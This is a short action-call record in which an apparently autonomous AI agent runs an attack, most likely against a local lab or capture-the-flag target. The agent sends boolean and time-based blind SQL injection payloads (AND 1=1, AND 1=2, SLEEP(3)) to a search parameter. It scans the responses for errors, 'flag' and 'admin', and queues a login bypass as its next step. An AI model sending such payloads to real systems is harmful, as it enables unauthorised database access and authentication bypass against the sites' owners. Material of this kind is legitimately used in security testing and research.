# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用布尔盲注验证GET参数q是否为活跃注入点

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 对比AND 1=1与AND 1=2响应差异确认注入活性","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:8080","concurrent":3,"delay-seconds":0,"https":"auto","keyword":"results","max-body-size":4096,"method":"GET","paths":"/search.php?q=test'+AND+1=1--+-\n/search.php?q=test'+AND+1=2--+-\n/search.php?q=test'+AND+SLEEP(3)--+-","redirect-times":3,"regexp-match":"(?i)(error|warning|mysql|syntax|flag|admin)","timeout":10},"human_readable_thought":"用布尔盲注验证GET参数q是否为活跃注入点","identifier":"search_bool_blind_verify","next_movements":[{"id":"attempt_login_bypass","op":"doing"}]}
```

